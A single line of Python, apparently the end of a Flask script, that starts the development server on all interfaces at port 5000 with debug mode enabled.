    app.run(host="0.0.0.0", port=5000, debug=True)
